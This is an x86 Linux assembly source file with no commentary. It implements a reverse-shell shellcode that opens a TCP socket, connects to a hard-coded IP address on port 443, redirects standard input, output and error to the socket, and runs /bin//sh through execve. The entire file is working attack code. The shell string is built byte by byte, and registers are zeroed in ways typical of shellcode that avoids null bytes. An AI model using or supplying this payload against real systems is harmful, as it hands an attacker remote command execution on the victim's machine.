.intel_syntax noprefix
.section .text
.globl _start
_start:

	xor eax, eax
socket:

	add ax, 359
	xor ebx, ebx
	add ebx, 2 
	xor ecx, ecx
	add ecx, 1
	xor edx, edx
	int 0x80

connect:

	sub esp, 16
	mov BYTE PTR [esp], 2
	mov WORD PTR [esp+2], 0xbb01
	mov DWORD PTR [esp+4], 0x1d0f0a0a
	mov BYTE PTR [esp+9], 0
	mov BYTE PTR [esp+10], 0

	xor ebx, ebx
	add ebx, eax
	xor eax, eax
	add ax, 362
	lea ecx, [esp]
	xor edx, edx
	add dl, 16
	int 0x80
	xor ecx, ecx
	
dup2:

	xor eax, eax
	add eax, 63
	cmp ecx, 3
	je execve
	int 0x80
	inc ecx
	jmp dup2

execve:

	sub esp,10
	#mov DWORD PTR [esp], 0x6e69622f
	mov BYTE PTR [esp], 0x2f
	mov BYTE PTR [esp+1], 0x62
	mov BYTE PTR [esp+2], 0x69
	mov BYTE PTR [esp +3], 0x6e
	#mov DWORD PTR [esp+4], 0x68732f2f
	mov BYTE PTR [esp+4], 0x2f
	mov BYTE PTR [esp+5], 0x2f
	mov BYTE PTR [esp+6], 0x73
	mov BYTE PTR [esp +7], 0x68
	mov ebx, esp
	xor edx, edx

	push edx
	push ebx
	mov ecx, esp

	xor eax, eax
	add eax, 11
	int 0x80

exit:
	xor eax, eax
	add eax, 1
	sub ebx, 2
	int 0x80
